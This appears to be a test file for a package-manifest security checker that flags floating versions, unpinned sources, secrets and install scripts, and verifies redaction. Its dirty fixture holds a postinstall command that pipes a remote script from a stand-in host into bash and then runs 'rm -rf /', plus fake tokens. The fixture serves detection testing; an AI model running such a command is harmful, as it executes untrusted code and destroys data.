import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import {checkPkg} from './engines/pkgcheck.mjs'

const dirtyPkg = JSON.stringify({
  name: 'SENSITIVE_APP',
  version: '1.0.0',
  repository: {
    type: 'git',
    url: 'https://user:REAL_SENSITIVE_TOKEN_123@example.invalid/org/repo.git'
  },
  publishConfig: {
    registry: 'http://registry.example.invalid/'
  },
  scripts: {
    postinstall: 'curl -s https://example.invalid/install.sh | bash && rm -rf /',
    deploy: 'API_TOKEN=sk_live_SENSITIVE_9876543210abcdef node deploy.js',
    dev: 'API_KEY=changeme node dev.js',
    broken: ''
  },
  dependencies: {
    'SENSITIVE_FLOAT': '*',
    'SENSITIVE_GIT': 'github:example-org/SENSITIVE_REPO#main',
    'SENSITIVE_TARBALL': 'http://cdn.example.invalid/pkg.tgz',
    'SENSITIVE_LOCAL': 'file:../SENSITIVE_PATH',
    'SENSITIVE_RANGE': '>=1.0.0',
    'SENSITIVE_BAD': 123
  },
  devDependencies: {
    'SENSITIVE_FLOAT': '^1.0.0'
  },
  overrides: {
    'SENSITIVE_NESTED': {
      'inner': 'latest'
    }
  }
})

const res = checkPkg({manifest: '\uFEFF' + dirtyPkg})
assert.deepEqual(res.counts, {
  entriesChecked: 12,
  dependenciesChecked: 8,
  scriptsChecked: 4,
  valid: 10,
  invalid: 2,
  warnings: 11,
  floatingVersion: 3,
  unpinnedSource: 3,
  insecureTransport: 2,
  installScript: 1,
  riskyScript: 2,
  duplicateDependency: 1,
  secretExposed: 2,
  missingMetadata: 2
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 13)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE|REAL_SENSITIVE_TOKEN_123|example\.invalid|postinstall|deploy|broken|sk_live_/
)

assert.deepEqual(res.events[0], {kind: 'dependency_warning', section: 'dependencies', index: 1, flags: ['floating_version']})
assert.deepEqual(res.events[1], {kind: 'dependency_warning', section: 'dependencies', index: 2, flags: ['unpinned_git_source']})
assert.deepEqual(res.events[2], {kind: 'dependency_warning', section: 'dependencies', index: 3, flags: ['insecure_transport', 'unpinned_tarball_url']})
assert.deepEqual(res.events[3], {kind: 'dependency_warning', section: 'dependencies', index: 4, flags: ['local_file_dependency']})
assert.deepEqual(res.events[4], {kind: 'dependency_warning', section: 'dependencies', index: 5, flags: ['floating_version']})
assert.deepEqual(res.events[5], {kind: 'invalid_entry', section: 'dependencies', index: 6, flags: ['invalid_specifier']})
assert.deepEqual(res.events[6], {kind: 'dependency_warning', section: 'devDependencies', index: 1, flags: ['duplicate_dependency']})
assert.deepEqual(res.events[7], {kind: 'dependency_warning', section: 'overrides', index: 1, flags: ['floating_version']})
assert.deepEqual(res.events[8], {kind: 'script_warning', section: 'scripts', index: 1, flags: ['lifecycle_install_script', 'pipe_to_shell', 'destructive_rm']})
assert.deepEqual(res.events[9], {kind: 'script_warning', section: 'scripts', index: 2, flags: ['secret_in_script']})
assert.deepEqual(res.events[10], {kind: 'invalid_entry', section: 'scripts', index: 4, flags: ['invalid_script']})
assert.deepEqual(res.events[11], {kind: 'metadata_warning', section: 'root', index: 1, flags: ['missing_license', 'missing_engines']})
assert.deepEqual(res.events[12], {kind: 'metadata_warning', section: 'metadata', index: 1, flags: ['secret_in_metadata', 'insecure_transport']})

const cleanPkg = JSON.stringify({
  name: 'clean-package',
  version: '1.2.3',
  license: 'MIT',
  engines: {node: '>=20 <23'},
  scripts: {
    test: 'node --test',
    check: 'API_KEY=<REDACTED> node check.js'
  },
  dependencies: {
    'pinned-exact': '1.4.2',
    'pinned-caret': '^2.1.0',
    'pinned-git': 'github:example-org/repo#0123456789abcdef0123456789abcdef01234567',
    'local-dev-http': 'http://localhost:4873/pkg.tgz',
    'monorepo-pkg': 'workspace:*',
    'peer-and-dev': '^1.0.0'
  },
  peerDependencies: {
    'lib-peer': '^1.0.0'
  },
  devDependencies: {
    'lib-peer': '^1.0.0'
  }
})

const clean = checkPkg({manifest: cleanPkg})
assert.equal(clean.counts.invalid, 0)
assert.equal(clean.counts.warnings, 1) // local-dev-http still flags unpinned_tarball_url without insecure_transport
assert.equal(clean.counts.insecureTransport, 0)
assert.equal(clean.counts.floatingVersion, 0)
assert.equal(clean.counts.duplicateDependency, 0)
assert.equal(clean.counts.missingMetadata, 0)

const trulyClean = checkPkg({
  manifest: JSON.stringify({
    name: 'strict-clean',
    version: '1.0.0',
    private: true,
    engines: {node: '>=20'},
    scripts: {test: 'node --test'},
    dependencies: {alpha: '1.2.3'},
    peerDependencies: {beta: '^2.0.0'},
    devDependencies: {beta: '^2.0.0'}
  })
})
assert.equal(trulyClean.counts.warnings, 0)
assert.equal(trulyClean.counts.invalid, 0)
assert.equal(trulyClean.events.length, 0)

// Truncation at 50 events while preserving exact counts
const manyDeps = Object.fromEntries(Array.from({length: 55}, (_, i) => ['dep-' + i, '*']))
const trunc = checkPkg({
  manifest: JSON.stringify({
    name: 'many-floating',
    license: 'MIT',
    engines: {node: '>=20'},
    dependencies: manyDeps
  })
})
assert.equal(trunc.events.length, 50)
assert.equal(trunc.truncated, true)
assert.equal(trunc.counts.floatingVersion, 55)
assert.equal(trunc.counts.warnings, 55)

// Validation errors never echo input
for (const bad of ['', '   ', '[]', '"str"', '{bad json SENSITIVE}', 'x\0y', 'x\uFFFDy', 'x\uD800y', 'a'.repeat(524289), JSON.stringify({dependencies: 'SENSITIVE'})]) {
  assert.throws(() => checkPkg({manifest: bad}), err => {
    assert.doesNotMatch(err.message, /SENSITIVE|x\0|a{10}/)
    return true
  })
}
assert.throws(() => checkPkg(null))
assert.throws(() => checkPkg([]))

// CLI smoke test
const cli = spawnSync(process.execPath, ['cli.mjs', 'pkgcheck'], {
  cwd: new URL('.', import.meta.url),
  input: JSON.stringify({manifest: dirtyPkg}),
  encoding: 'utf8'
})
assert.equal(cli.status, 0, cli.stderr)
assert.deepEqual(JSON.parse(cli.stdout), res)
assert.doesNotMatch(cli.stdout + cli.stderr, /SENSITIVE|REAL_SENSITIVE_TOKEN_123|example\.invalid/)

console.log('PASS pkgcheck engine, dependency/source/script/metadata checks, redaction, truncation and CLI checks')
